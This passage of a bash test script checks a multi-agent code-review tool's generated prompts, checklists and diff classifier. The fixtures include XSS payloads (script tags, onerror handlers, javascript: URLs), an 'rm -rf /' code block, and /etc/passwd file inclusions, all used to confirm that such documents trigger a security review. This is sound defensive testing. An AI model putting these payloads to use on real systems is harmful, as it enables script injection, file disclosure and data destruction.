#!/usr/bin/env bash
# Tests for the wiring squad generates for a run: the Manager system prompt, the
# per-lens review checklists, the diff classifier, the lens-result writer and
# the review merge.
#
#   ./test-squad-wiring.sh
#
# Everything runs through `squad gen-helpers <dir>`, which writes the whole
# generated surface and exits without a tmux server, a worktree, a pane or a
# single agent. Stubs for tmux, claude and codex sit first on PATH so that a
# generation step which tried to launch anything would be caught rather than
# silently succeeding.
#
# The token cost of the review phase is what most of these assertions are
# about. The Manager prompt used to paste the whole merged checklist into BOTH
# review task files every round and to command both lenses unconditionally; the
# assertions below pin the replacement rules in place, including the ones that
# must NOT have been relaxed - full-diff review, lens independence, and
# fail-safe skipping.

set -uo pipefail

SQUAD="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/squad"
[[ -f "$SQUAD" ]] || { echo "cannot find squad next to this script" >&2; exit 1; }

PASS=0
FAIL=0

ok() { printf '  ok   %s\n' "$1"; PASS=$((PASS + 1)); }
no() { printf '  FAIL %s\n' "$1"; printf '       %s\n' "${2:-}"; FAIL=$((FAIL + 1)); }

check_eq() {
  local label="$1" want="$2" got="$3"
  if [[ "$want" == "$got" ]]; then ok "$label"; else no "$label" "want [$want] got [$got]"; fi
}

check_ne() {
  local label="$1" a="$2" b="$3"
  if [[ "$a" != "$b" ]]; then ok "$label"; else no "$label" "both were [$a]"; fi
}

check_contains() {
  local label="$1" haystack="$2" needle="$3"
  if [[ "$haystack" == *"$needle"* ]]; then ok "$label"; else no "$label" "missing [$needle]"; fi
}

check_absent() {
  local label="$1" haystack="$2" needle="$3"
  if [[ "$haystack" != *"$needle"* ]]; then ok "$label"; else no "$label" "unexpected [$needle]"; fi
}

check_file() {
  local label="$1" path="$2"
  if [[ -f "$path" ]]; then ok "$label"; else no "$label" "no such file: $path"; fi
}

# This script runs without `set -e`, so mktemp is checked explicitly. An empty
# ROOT would turn every "$ROOT/bin" below into an absolute /bin, and the EXIT
# trap into an `rm -rf` of something that is not ours.
ROOT="$(mktemp -d "${TMPDIR:-/tmp}/squad-wiring-test.XXXXXX")" || exit 1
[[ -n "$ROOT" && -d "$ROOT" ]] || {
  echo "cannot create a temporary directory; refusing to run" >&2
  exit 1
}
trap 'rm -rf "${ROOT:?}"' EXIT

mkdir -p "$ROOT/bin"

# ---------------------------------------------------------------- tmux stub
#
# Logs every invocation and answers nothing. gen-helpers must not call tmux at
# all; one of the assertions below exists precisely to prove that.
cat > "$ROOT/bin/tmux" <<'STUB'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$TMUX_STUB_LOG"
exit 0
STUB
chmod +x "$ROOT/bin/tmux"

# ------------------------------------------------------- agent binary stubs
#
# If squad ever launched an agent while generating helpers, these record it and
# the assertion below fails. They deliberately do NOT behave like the real CLIs.
for agent_bin in claude codex; do
  cat > "$ROOT/bin/$agent_bin" <<STUB
#!/usr/bin/env bash
printf '$agent_bin %s\n' "\$*" >> "\$AGENT_STUB_LOG"
exit 0
STUB
  chmod +x "$ROOT/bin/$agent_bin"
done

export TMUX_STUB_LOG="$ROOT/tmux.log"
export AGENT_STUB_LOG="$ROOT/agent.log"
: > "$TMUX_STUB_LOG"
: > "$AGENT_STUB_LOG"
export PATH="$ROOT/bin:$PATH"

# Hermetic roots: never the PO's real state or worktrees.
export SQUAD_STATE_ROOT="$ROOT/state"
export SQUAD_WORKTREE_ROOT="$ROOT/worktrees"

# squad hands every subcommand to squad-herdr when this is set outside tmux.
# These tests are about squad's own generation, so make sure it is not.
unset HERDR_PANE_ID

# --no-verify / hooksPath: the PO's global hooks must not run in a test repo.
git_quiet() {
  git -c commit.gpgsign=false -c core.hooksPath=/dev/null "$@"
}

echo "squad wiring tests"
echo ""

# ============================================================== gen-helpers ==
echo "squad gen-helpers (the whole generated surface, nothing launched)"

GEN="$ROOT/gen"
GEN_OUT="$ROOT/gen.out"
"$SQUAD" gen-helpers "$GEN" > "$GEN_OUT" 2>&1
GEN_RC=$?
check_eq "gen-helpers succeeds" "0" "$GEN_RC"
[[ -d "$GEN" ]] || { echo "no generated directory; see $GEN_OUT" >&2; cat "$GEN_OUT" >&2; exit 1; }

check_eq "no agent binary is invoked by gen-helpers" "" "$(cat "$AGENT_STUB_LOG")"
check_eq "no tmux command is invoked by gen-helpers" "" "$(cat "$TMUX_STUB_LOG")"

# gen-helpers writes fixed filenames by plain redirection, and redirection
# follows a symlink already sitting at one of those names. A reused or hostile
# target directory could therefore have squad overwrite any file the caller can
# write, so the target must be one this command can own: absent, or empty.
VICTIM="$ROOT/victim.txt"
printf 'PRECIOUS\n' > "$VICTIM"
HOSTILE="$ROOT/hostile"
mkdir -p "$HOSTILE"
ln -s "$VICTIM" "$HOSTILE/run-coder"
HOSTILE_OUT="$("$SQUAD" gen-helpers "$HOSTILE" 2>&1)"
check_ne "gen-helpers refuses a directory with a pre-existing symlink" "0" "$?"
check_contains "gen-helpers says why it refused" "$HOSTILE_OUT" "not empty"
check_eq "the symlink target is untouched" "PRECIOUS" "$(cat "$VICTIM")"
if [[ -L "$HOSTILE/run-coder" ]]; then
  ok "the symlink itself was not replaced by a generated helper"
else
  no "the symlink itself was not replaced by a generated helper" "it is no longer a symlink"
fi

# The target directory being a symlink is refused too, before anything is
# written inside whatever it points at.
LINKED="$ROOT/linked-target"
mkdir -p "$ROOT/real-target"
ln -s "$ROOT/real-target" "$LINKED"
LINKED_OUT="$("$SQUAD" gen-helpers "$LINKED" 2>&1)"
check_ne "gen-helpers refuses a symlinked target directory" "0" "$?"
check_contains "gen-helpers names the symlink problem" "$LINKED_OUT" "is a symlink"
check_eq "nothing was written through the symlinked directory" "" "$(ls -A "$ROOT/real-target")"

# A target that exists but is not a directory at all.
NOTDIR="$ROOT/not-a-dir"
printf 'x\n' > "$NOTDIR"
"$SQUAD" gen-helpers "$NOTDIR" >/dev/null 2>&1
check_ne "gen-helpers refuses a target that is not a directory" "0" "$?"
check_eq "the non-directory target is untouched" "x" "$(cat "$NOTDIR")"

# An EMPTY directory is still fine: that is what every other case here uses.
mkdir -p "$ROOT/empty-target"
"$SQUAD" gen-helpers "$ROOT/empty-target" >/dev/null 2>&1
check_eq "gen-helpers accepts an existing empty directory" "0" "$?"

check_file "the Manager prompt is generated" "$GEN/manager-prompt.md"
check_file "the resume prompt is generated" "$GEN/manager-resume-prompt.md"
check_file "review-schema.json is generated" "$GEN/review-schema.json"
check_file "the diff classifier is generated" "$GEN/classify-diff"
check_file "the lens-result writer is generated" "$GEN/write-lens-result"
check_file "merge-reviews is generated" "$GEN/merge-reviews"

for helper in classify-diff write-lens-result merge-reviews run-review; do
  check_eq "the generated $helper is valid bash" "0" \
    "$(bash -n "$GEN/$helper" >/dev/null 2>&1; echo $?)"
  if [[ -x "$GEN/$helper" ]]; then
    ok "the generated $helper is executable"
  else
    no "the generated $helper is executable" "not +x: $GEN/$helper"
  fi
done

# review-schema.json is a contract with the separate squad-cockpit repository.
# Five top-level keys, additionalProperties:false, and nothing else.
SCHEMA_KEYS="$(jq -r '.properties | keys | join(",")' "$GEN/review-schema.json")"
check_eq "review-schema.json still has exactly its five keys" \
  "must_fix,should_fix,summary,test_gaps,verdict" "$SCHEMA_KEYS"
check_eq "review-schema.json still refuses extra properties" \
  "false" "$(jq -r '.additionalProperties' "$GEN/review-schema.json")"

echo ""

# ========================================================= the Manager prompt ==
echo "the generated Manager prompt (what it no longer says, and what it must)"

# The Manager prompt is a small always-on core plus per-phase guides that the
# Manager reads when it enters a phase (guide/*.md). The invariants below may
# live in either, so they are asserted against the two together; the core's
# size is pinned on its own, because keeping it small is the point.
PROMPT="$(cat "$GEN/manager-prompt.md" "$GEN"/guide/*.md)"
core_bytes="$(wc -c < "$GEN/manager-prompt.md" | tr -d ' ')"
if (( core_bytes < 12000 )); then
  ok "the always-on core prompt stays under 12KB ($core_bytes bytes)"
else
  no "the always-on core prompt stays under 12KB" "$core_bytes bytes"
fi
for g in plan implement review fix report parent; do
  check_file "guide/$g.md is generated" "$GEN/guide/$g.md"
done

# What the token-cost work removed.
check_absent "the prompt no longer commands pasting the checklist into a task" \
  "$PROMPT" "Paste its contents"
check_absent "the prompt no longer commands running both lenses every round" \
  "$PROMPT" "ALWAYS run BOTH lenses"
check_absent "the prompt does not tell the Manager to cat the merged checklist" \
  "$PROMPT" "cat '$GEN/checklist.merged.md'"

# What must be there instead. The full-diff rule is the one the PO explicitly
# refused to trade away for cheaper rounds.
# Round 1 is still the full diff. What changed is that LATER rounds may narrow
# to the delta - and every failure around that narrowing widens back to full.
check_contains "the prompt keeps round 1 on the full uncommitted diff" \
  "$PROMPT" "Round 1 reviews the FULL uncommitted diff."
check_contains "the prompt states the round-2+ delta rule" \
  "$PROMPT" "Round 2 and later review only what"
check_contains "the prompt makes every delta failure fall back to full" \
  "$PROMPT" "EVERY failure around the delta falls back to the FULL diff"
check_contains "the prompt forbids narrowing a full round by hand" \
  "$PROMPT" "never decide it yourself, and never narrow a full round by hand"
check_contains "the prompt says the delta is the primary scope, not a blindfold" \
  "$PROMPT" "the delta is the PRIMARY"
check_contains "the prompt tells the lens it may read beyond the delta" \
  "$PROMPT" "MAY and SHOULD read the surrounding"
check_contains "the prompt keeps the skip decision on the full change" \
  "$PROMPT" "always computed on the FULL change, never on the"
check_contains "the prompt orders the baseline captured AFTER the review" \
  "$PROMPT" "Run it AFTER the review, never before."
check_contains "the prompt hands each lens only its OWN previous findings" \
  "$PROMPT" "Never the other lens's findings"
check_contains "the prompt states the skip rule in one sentence" \
  "$PROMPT" "A review lens is skipped ONLY when every path the change touches - both"
check_contains "the skip rule sentence names the unknown-means-run part" \
  "$PROMPT" "classifier does not recognise - runs it."
check_contains "the skip rule sentence covers deletions and both rename sides" \
  "$PROMPT" "sides of a rename, and deletions too"
check_contains "the skip rule sentence excludes executables from documentation" \
  "$PROMPT" "non-executable media"
check_contains "the skip rule sentence says the content is read, not the name" \
  "$PROMPT" "read in full and found free of active content"
check_contains "the skip rule sentence names the unreadable cases" \
  "$PROMPT" "large, binary, deleted or unreadable to vouch for"
check_contains "the prompt says a docs extension is not sufficient on its own" \
  "$PROMPT" "A documentation extension is necessary but NOT sufficient"
check_contains "the prompt states the carry-forward rule" \
  "$PROMPT" "Carry-forward is the narrow exception,"
check_contains "the carry-forward rule defaults to re-running" \
  "$PROMPT" "the DEFAULT is re-run"
check_contains "the carry-forward rule resolves doubt by re-running" \
  "$PROMPT" "When in doubt, re-run."
check_contains "the prompt states lens independence as absolute" \
  "$PROMPT" "LENS INDEPENDENCE IS ABSOLUTE"
check_contains "lens independence covers carried and skipped lenses too" \
  "$PROMPT" "re-run lens, for a carried-forward lens and for a skipped one alike"
check_contains "the prompt states the round cap" \
  "$PROMPT" "There is a HARD cap of 4 review rounds"
check_contains "the round cap requires marking PO instead of another fix round" \
  "$PROMPT" "await-po' mark 'review round cap"
check_contains "round 1 still runs both lenses" \
  "$PROMPT" "Round 1, the first review of this run, ALWAYS runs BOTH lenses"

# The per-lens checklists are REFERENCED, and the read is not optional.
check_contains "the correctness task references its own lens checklist" \
  "$PROMPT" "must name $GEN/checklist.correctness.md as a file Advisor MUST"
check_contains "the security task references its own lens checklist" \
  "$PROMPT" "must name $GEN/checklist.security.md as a file Advisor MUST"
check_contains "the prompt requires a files-to-read section" \
  "$PROMPT" 'a "Files to read before reviewing" section'
check_contains "the merged checklist is named as the audit record, not an input" \
  "$PROMPT" "the merged file is the audit record, not a review input"
check_contains "the empty per-lens checklist case still works" \
  "$PROMPT" '(no checklist items)'

# The writing conventions. The Coder's own system prompt carries them too, so
# they survive a Manager that forgets to restate them.
check_contains "the prompt carries the writing conventions" \
  "$PROMPT" "## Writing conventions"
check_contains "the conventions keep comments to what the code cannot say" \
  "$PROMPT" "Comment only what the code cannot say"
check_contains "the conventions keep squad-local detail out of the code" \
  "$PROMPT" "never belongs in source code"
check_contains "the conventions ask for English unless the project says otherwise" \
  "$PROMPT" "Write English. The exception is a project that asks for another"
# The Coder's system prompt (run-coder) carries the conventions, so the Manager
# is no longer asked to restate them in every task file - that was measured as
# pure output-token cost. What a fix task must still say is where the ID goes.
check_absent "the prompt no longer asks every Coder task to restate the conventions" \
  "$PROMPT" "Every Coder task file MUST restate the writing conventions"
check_contains "the prompt says a fix task keeps the checklist ID out of the code" \
  "$PROMPT" "belongs in the task file only"
check_contains "the fix round keeps the checklist ID out of the code" \
  "$PROMPT" "must not appear in the code"
check_contains "convention violations are should_fix, never must_fix" \
  "$PROMPT" "go in should_fix,"
CODER_SYS="$(sed -n 's/^  --append-system-prompt "\(.*\)" \\$/\1/p' "$GEN/run-coder")"
check_contains "the Coder system prompt carries the comment rule" \
  "$CODER_SYS" "Comment only what the code cannot say"
check_contains "the Coder system prompt names the review ID as off limits" \
  "$CODER_SYS" "never write a review checklist ID such as SEC-001"
check_contains "the Coder system prompt asks for English" \
  "$CODER_SYS" "commit messages and pull-request descriptions in English"

# The output contract must stay FIRST in the review task file. That is a
# hard-won property: a lens that answers in prose costs a whole re-run.
check_contains "the output contract is still required first in the task file" \
  "$PROMPT" "### The output contract (put it FIRST in every review task file)"
check_contains "the correctness section repeats that the contract stays first" \
  "$PROMPT" "the contract stays FIRST in"

# ...and the contract section must physically precede both lens sections, or
# the Manager reads the lens instructions before it knows the contract exists.
contract_line="$(grep -n -F -m1 '### The output contract' "$GEN/guide/review.md" | cut -d: -f1)"
correctness_line="$(grep -n -F -m1 '### Ask Advisor for a CORRECTNESS review' "$GEN/guide/review.md" | cut -d: -f1)"
security_line="$(grep -n -F -m1 '### Ask Advisor for a SECURITY review' "$GEN/guide/review.md" | cut -d: -f1)"
if [[ -n "$contract_line" && -n "$correctness_line" && "$contract_line" -lt "$correctness_line" ]]; then
  ok "the output contract section precedes the correctness lens section"
else
  no "the output contract section precedes the correctness lens section" \
    "contract at [$contract_line], correctness at [$correctness_line]"
fi
if [[ -n "$security_line" && "$contract_line" -lt "$security_line" ]]; then
  ok "the output contract section precedes the security lens section"
else
  no "the output contract section precedes the security lens section" \
    "contract at [$contract_line], security at [$security_line]"
fi

# The skip rule sentence lives in the helper AND the prompt, and must not drift.
RULE="A review lens is skipped ONLY when every path the change touches - both"
check_contains "the classifier states the same skip rule sentence" \
  "$(cat "$GEN/classify-diff")" "$RULE"

# The resume prompt is the Manager prompt plus a migration note, so every rule
# above has to survive into it too.
RESUME_PROMPT="$(cat "$GEN/manager-resume-prompt.md")"
check_contains "the resume prompt points the Manager at the phase guides" "$RESUME_PROMPT" "guide/<phase>.md"
check_absent "the resume prompt does not command pasting the checklist" \
  "$RESUME_PROMPT" "Paste its contents"

echo ""

# ==================================================== per-lens review checklists ==
echo "per-lens checklists (derived from the merged file, nothing lost)"

check_file "checklist.merged.md is still written" "$GEN/checklist.merged.md"
check_file "checklist.correctness.md is generated" "$GEN/checklist.correctness.md"
check_file "checklist.security.md is generated" "$GEN/checklist.security.md"

# The `- [ID] question` parse contract is shared with vet. Only column-0 bullets
# are items, which is what keeps the retired-ID block out of every derived file.
merged_ids="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$GEN/checklist.merged.md" | sort -u)"
correctness_ids="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$GEN/checklist.correctness.md" | sort -u)"
security_ids="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$GEN/checklist.security.md" | sort -u)"

check_ne "the merged checklist actually has items" "" "$merged_ids"

missing=""
for id in $merged_ids; do
  if [[ "$correctness_ids" != *"$id"* && "$security_ids" != *"$id"* ]]; then
    missing="$missing $id"
  fi
done
check_eq "every merged checklist ID lands in at least one lens file" "" "$missing"

# The split has to be a real split, not two copies of the same list.
check_contains "SEC items reach the security lens" "$security_ids" "SEC-001"
check_absent "SEC items do not reach the correctness lens" "$correctness_ids" "SEC-001"
check_contains "COR items reach the correctness lens" "$correctness_ids" "COR-001"
check_absent "COR items do not reach the security lens" "$security_ids" "COR-001"
# Security-adjacent categories genuinely serve both lenses.
for shared_id in DAT-002 ERR-001 COMPAT-001; do
  check_contains "$shared_id serves the correctness lens" "$correctness_ids" "$shared_id"
  check_contains "$shared_id serves the security lens" "$security_ids" "$shared_id"
done

# The vet parse contract again, from the other side: an indented retired ID must
# never appear as an item in anything squad generates. Both sentinels must be
# IDs that are STILL retired - INTEG-001 was one until it came back as a live
# item, at which point the security-side check stayed green because the item is
# correctness-only, and stopped testing the parse contract at all.
check_absent "no retired ID leaks into the correctness lens file" \
  "$correctness_ids" "MNT-001"
check_absent "no retired ID leaks into the security lens file" \
  "$security_ids" "OBS-001"

# The correctness-only prefixes beyond COR: contrast, stale prose and an
# unconsumed form field cost the security lens tokens and tell it nothing, so
# the routing must keep them out of it rather than fall through to the
# unknown-prefix default of BOTH.
for own_id in A11Y-001 DOC-001 INTEG-001 TEST-001 PERF-001 ARCH-001 UI-001 JA-001; do
  check_contains "$own_id reaches the correctness lens" "$correctness_ids" "$own_id"
  check_absent "$own_id does not reach the security lens" "$security_ids" "$own_id"
done

# An unrecognised prefix is fail-safe: it goes to BOTH lenses rather than
# vanishing from the review.
PROJ="$ROOT/proj-checklist"
mkdir -p "$PROJ"
cat > "$PROJ/checklist.md" <<'CHECKLIST'
# project lenses

- [SEC-001] Project override of the authorization lens?
- [WEIRD-001] Does the thing nobody has a prefix for still get reviewed?
CHECKLIST
GEN_PROJ="$ROOT/gen-proj"
SQUAD_REVIEW_CHECKLIST="$PROJ/checklist.md" "$SQUAD" gen-helpers "$GEN_PROJ" >/dev/null 2>&1
proj_correctness="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$GEN_PROJ/checklist.correctness.md")"
proj_security="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$GEN_PROJ/checklist.security.md")"
check_contains "an unknown ID prefix reaches the correctness lens" "$proj_correctness" "WEIRD-001"
check_contains "an unknown ID prefix reaches the security lens" "$proj_security" "WEIRD-001"

# A lens with no items says so instead of failing.
EMPTY="$ROOT/empty-checklist"
mkdir -p "$EMPTY"
printf '# nothing here\n\nNo items at all.\n' > "$EMPTY/checklist.md"
GEN_EMPTY="$ROOT/gen-empty"
SQUAD_REVIEW_CHECKLIST="$EMPTY/checklist.md" "$SQUAD" gen-helpers "$GEN_EMPTY" >/dev/null 2>&1
check_contains "an empty correctness checklist says so" \
  "$(cat "$GEN_EMPTY/checklist.correctness.md")" "(no checklist items)"
check_contains "an empty security checklist says so" \
  "$(cat "$GEN_EMPTY/checklist.security.md")" "(no checklist items)"

echo ""

# ==================================================================== classifier ==
echo "classify-diff (docs and media skip; anything else, known or not, runs)"

CLASSIFY="$GEN/classify-diff"
CAPTURE="$GEN/capture-review-baseline"

# classify-diff takes seven paths. Wrapping it keeps every call site below
# readable and makes the next arity change one edit instead of thirteen. The
# baseline, delta and changed-file paths are derived from the scope path, so
# each case stays isolated from every other; a test that drives delta rounds
# passes its own baseline path explicitly.
classify() {
  local repo="$1" scope="$2" round="$3" max="$4" baseline="${5:-$2.baseline}"
  "$CLASSIFY" "$repo" "$scope" "$round" "$max" "$baseline" "$scope.delta" "$scope.changed"
}

# Each case gets its own repository so the path list is exactly the files named.
# The scope and round files live OUTSIDE it, or they would be untracked files in
# the very diff being classified.
classify_case() {
  local label="$1"
  shift
  local case_dir scope round
  case_dir="$(mktemp -d "$ROOT/classify.XXXXXX")"
  scope="$case_dir.scope"
  round="$case_dir.round"
  git_quiet init -q "$case_dir/repo" 2>/dev/null
  git_quiet -C "$case_dir/repo" commit -q --allow-empty -m init 2>/dev/null
  local target
  for target in "$@"; do
    mkdir -p "$case_dir/repo/$(dirname "$target")"
    printf 'content\n' > "$case_dir/repo/$target"
  done
  if ! classify "$case_dir/repo" "$scope" "$round" 3 >/dev/null 2>&1; then
    no "$label" "classify-diff exited non-zero"
    return
  fi
  CLASSIFY_SCOPE="$(sed -n 's/^scope=//p' "$scope")"
  CLASSIFY_SECURITY="$(sed -n 's/^security=//p' "$scope")"
  CLASSIFY_CORRECTNESS="$(sed -n 's/^correctness=//p' "$scope")"
}

classify_case "docs only" README.md docs/guide.md docs/screenshot.png
check_eq "a docs-and-media-only diff is classified docs-only" "docs-only" "$CLASSIFY_SCOPE"
check_eq "a docs-only diff may skip the security lens" "skip" "$CLASSIFY_SECURITY"
check_eq "a docs-only diff may skip the correctness lens" "skip" "$CLASSIFY_CORRECTNESS"

# The inert formats that keep the docs-only case meaningful must stay inert, or
# removing the active ones above would have quietly deleted the whole feature.
classify_case "inert docs and media" \
  notes.md guide.rst book.adoc plan.org raw.txt img/a.png img/b.gif clip/c.mp4
check_eq "plain markup and real media are still documentation" \
  "docs-only" "$CLASSIFY_SCOPE"

# ---------------------------------------------------------------------------
# A path list far larger than the pipe buffer.
#
# The classifier used to take the first code path with `| head -n 1`. `head`
# closes the pipe after the line it wants, SIGPIPE kills `sort` upstream,
# pipefail makes that the exit status of the assignment, and set -e took the
# whole classifier down with exit 141 - no scope file, no delta file and no
# changed-file list, so every later round lost the delta scope and re-read the
# full diff. It is invisible while the path list fits in the pipe buffer, so
# the only test that can see it is one whose list does not: hence the file
# count, deliberately several times past any pipe buffer in use.
BIG_DIR="$(mktemp -d "$ROOT/classify-big.XXXXXX")"
git_quiet init -q "$BIG_DIR/repo" 2>/dev/null
git_quiet -C "$BIG_DIR/repo" commit -q --allow-empty -m init 2>/dev/null
mkdir -p "$BIG_DIR/repo/app/models/generated"
awk 'BEGIN { for (i = 1; i <= 3000; i++) printf "app/models/generated/thing_%05d.rb\n", i }' \
  > "$BIG_DIR/paths.txt"
while IFS= read -r big_path; do
  printf 'class Thing; end\n' > "$BIG_DIR/repo/$big_path"
done < "$BIG_DIR/paths.txt"
BIG_BYTES="$(wc -c < "$BIG_DIR/paths.txt" | tr -d '[:space:]')"
if classify "$BIG_DIR/repo" "$BIG_DIR.scope" "$BIG_DIR.round" 3 >/dev/null 2>&1; then
  ok "classify-diff survives a $BIG_BYTES-byte path list (no SIGPIPE)"
else
  no "classify-diff survives a $BIG_BYTES-byte path list (no SIGPIPE)" \
    "it exited non-zero; 141 is the SIGPIPE regression this case exists for"
fi
check_eq "a 3000-file code change is still classified code" \
  "code" "$(sed -n 's/^scope=//p' "$BIG_DIR.scope" 2>/dev/null)"
check_eq "the first code path is reported from the large list" \
  "app/models/generated/thing_00001.rb" \
  "$(sed -n 's/^first_code_path=//p' "$BIG_DIR.scope" 2>/dev/null)"

# ---------------------------------------------------------------------------
# A documentation EXTENSION is necessary but not sufficient: markup can carry
# active content, so the classifier reads the file. These drive one document at
# a time with exact content, alongside an inert baseline document, so the
# verdict can only have come from the document under test.
#
# doc_content_case <label> <filename> <content...>
doc_content_case() {
  local label="$1" name="$2"
  shift 2
  local case_dir
  case_dir="$(mktemp -d "$ROOT/sniff.XXXXXX")"
  git_quiet init -q "$case_dir/repo" 2>/dev/null
  printf 'inert baseline prose\n' > "$case_dir/repo/BASE.md"
  git_quiet -C "$case_dir/repo" add -A 2>/dev/null
  git_quiet -C "$case_dir/repo" commit -qm init 2>/dev/null
  printf '%s' "$*" > "$case_dir/repo/$name"
  classify "$case_dir/repo" "$case_dir.scope" "$case_dir.round" 3 >/dev/null 2>&1
  SNIFF_SCOPE="$(sed -n 's/^scope=//p' "$case_dir.scope")"
  SNIFF_SECURITY="$(sed -n 's/^security=//p' "$case_dir.scope")"
  SNIFF_DIR="$case_dir"
  SNIFF_LABEL="$label"
}

active_doc() {
  doc_content_case "$@"
  check_eq "a document carrying $SNIFF_LABEL runs the security lens" \
    "run" "$SNIFF_SECURITY"
}

inert_doc() {
  doc_content_case "$@"
  check_eq "$SNIFF_LABEL is still documentation" "docs-only" "$SNIFF_SCOPE"
}

active_doc "an HTML script element" doc.md '# Title
<script>alert(1)</script>'
active_doc "an uppercase SCRIPT element" doc.md '<SCRIPT SRC=evil.js>'
active_doc "an iframe" doc.rst 'text
<iframe src=x></iframe>'
active_doc "an object element" doc.md '<object data=x>'
active_doc "an embed element" doc.md '<embed src=x>'
active_doc "an inline svg" doc.md '<svg onload=alert(1)></svg>'
active_doc "an onerror event handler" doc.md '<img src=x onerror=alert(1)>'
active_doc "an uppercase ONLOAD handler" doc.md '<body ONLOAD="go()">'
active_doc "a javascript: URL" doc.md '[click](javascript:alert(1))'
active_doc "a data:text/html URL" doc.md '[x](data:text/html;base64,zz)'
active_doc "a leading shebang" doc.md '#!/bin/sh
echo hi'
active_doc "an org source block" notes.org '#+begin_src sh
rm -rf /
#+end_src'
active_doc "an uppercase org BEGIN_SRC" notes.org '#+BEGIN_SRC emacs-lisp
(shell-command "x")
#+END_SRC'
active_doc "an org file inclusion" notes.org '#+include: "/etc/passwd"'
active_doc "a reStructuredText raw block" doc.rst 'Title
.. raw:: html

   <script>x</script>'
active_doc "an AsciiDoc inclusion" doc.adoc 'include::/etc/passwd[]'
active_doc "an AsciiDoc passthrough" doc.adoc 'pass:[<script>x</script>]'

# The other half of the same rule: sniffing must not flag ordinary prose, or
# every documentation round pays for two lenses and the feature is pointless.
# shellcheck disable=SC2016  # the backticks are literal markdown, not a subshell.
inert_doc "ordinary markdown" doc.md '# Title

Prose, a `code` span, and a list:

- one
- two'
inert_doc "markdown with a fenced shell sample" doc.md '# How to run

```sh
#!/bin/sh
echo hello
```
A shebang inside a fence is a code sample, not a runnable file.'
inert_doc "prose that merely mentions a script" doc.md \
  'This describes the script we run nightly.'
inert_doc "prose with words containing on before an equals sign" doc.md \
  'configuration=yes, monitoring=true, comparison=equal, position=absolute'
inert_doc "plain reStructuredText" doc.rst 'Title
=====

Body text only.'
inert_doc "plain AsciiDoc" doc.adoc '= Title

Body text.'
inert_doc "plain org" notes.org '* Heading
Notes, no source blocks.'
inert_doc "plain text" notes.txt 'just text'
inert_doc "an extensionless README" README 'Project readme, plain prose.'

# Fail-safe: a document whose content cannot be read or vouched for is CODE.
# Deterministic binary, not /dev/urandom: 400 random bytes contain no NUL about
# one run in five, which would make this test flaky rather than wrong.
doc_content_case "binary content" doc.md 'placeholder'
printf '\211PNG\r\n\032\n\000\000\000\015IHDR\000\000\001\000' > "$SNIFF_DIR/repo/doc.md"
classify "$SNIFF_DIR/repo" "$SNIFF_DIR.scope2" "$SNIFF_DIR.round2" 3 >/dev/null 2>&1
check_eq "a binary file with a docs extension is code" \
  "run" "$(sed -n 's/^security=//p' "$SNIFF_DIR.scope2")"

doc_content_case "NUL byte" doc.md 'placeholder'
printf 'a\000b\n' > "$SNIFF_DIR/repo/doc.md"
classify "$SNIFF_DIR/repo" "$SNIFF_DIR.scope2" "$SNIFF_DIR.round2" 3 >/dev/null 2>&1
check_eq "a NUL byte in a docs file makes it code" \
  "run" "$(sed -n 's/^security=//p' "$SNIFF_DIR.scope2")"

doc_content_case "oversized" doc.md 'placeholder'
head -c 1200000 /dev/zero | tr '\0' 'a' > "$SNIFF_DIR/repo/doc.md"
classify "$SNIFF_DIR/repo" "$SNIFF_DIR.scope2" "$SNIFF_DIR.round2" 3 >/dev/null 2>&1
check_eq "a docs file past the sniff bound is code" \
  "run" "$(sed -n 's/^security=//p' "$SNIFF_DIR.scope2")"

doc_content_case "under the bound" doc.md 'placeholder'
head -c 900000 /dev/zero | tr '\0' 'a' > "$SNIFF_DIR/repo/doc.md"
classify "$SNIFF_DIR/repo" "$SNIFF_DIR.scope2" "$SNIFF_DIR.round2" 3 >/dev/null 2>&1
check_eq "a large but readable docs file is still documentation" \
  "skip" "$(sed -n 's/^security=//p' "$SNIFF_DIR.scope2")"

doc_content_case "unreadable" doc.md 'plain prose'
chmod 000 "$SNIFF_DIR/repo/doc.md"
classify "$SNIFF_DIR/repo" "$SNIFF_DIR.scope2" "$SNIFF_DIR.round2" 3 >/dev/null 2>&1
check_eq "an unreadable docs file is code" \
  "run" "$(sed -n 's/^security=//p' "$SNIFF_DIR.scope2")"
chmod 644 "$SNIFF_DIR/repo/doc.md"

# Everything below must RUN the security lens. Each is one of the categories the
# skip rule sentence names out loud, plus an extension nobody has heard of.
run_case() {
  local what="$1"
  shift
  classify_case "$what runs security" "$@"
  check_eq "a $what runs the security lens" "run" "$CLASSIFY_SECURITY"
}

# Formats that LOOK like documentation or media but can carry executable or
# active content by specification. Each of these was on the docs allow-list once
# and skipped the security lens on its own.
run_case "MDX document"        README.md docs/page.mdx
run_case "SVG image"           README.md docs/diagram.svg
run_case "PDF document"        README.md docs/manual.pdf
run_case "Illustrator file"    README.md docs/logo.ai
run_case "HTML page"           README.md docs/index.html

run_case "shell script"        README.md deploy.sh
run_case "config file"         docs/x.md config/database.yml
run_case "dependency lockfile" README.md Gemfile.lock
run_case "CI definition"       README.md .github/workflows/ci.yml
run_case "database migration"  README.md db/migrate/20260101_add_users.rb
run_case "schema file"         README.md db/schema.rb
run_case "routes definition"   README.md config/routes.rb
run_case "template"            README.md app/views/users/index.html.erb
run_case "env sample"          README.md .env.example
run_case "unknown extension"   README.md thing.qqzz
run_case "extensionless file"  README.md bin/deploy
run_case "requirements.txt"    README.md requirements.txt

# An empty diff is not a docs-only diff. It is unclassified, and unclassified
# means run.
classify_case "empty diff"
check_eq "an empty diff is not treated as docs-only" "no-changes" "$CLASSIFY_SCOPE"
check_eq "an empty diff still runs the security lens" "run" "$CLASSIFY_SECURITY"

# A staged code file behind an unstaged docs edit must not look like docs-only.
STAGED_DIR="$(mktemp -d "$ROOT/staged.XXXXXX")"
git_quiet init -q "$STAGED_DIR/repo" 2>/dev/null
git_quiet -C "$STAGED_DIR/repo" commit -q --allow-empty -m init 2>/dev/null
printf 'x\n' > "$STAGED_DIR/repo/app.rb"
git_quiet -C "$STAGED_DIR/repo" add app.rb 2>/dev/null
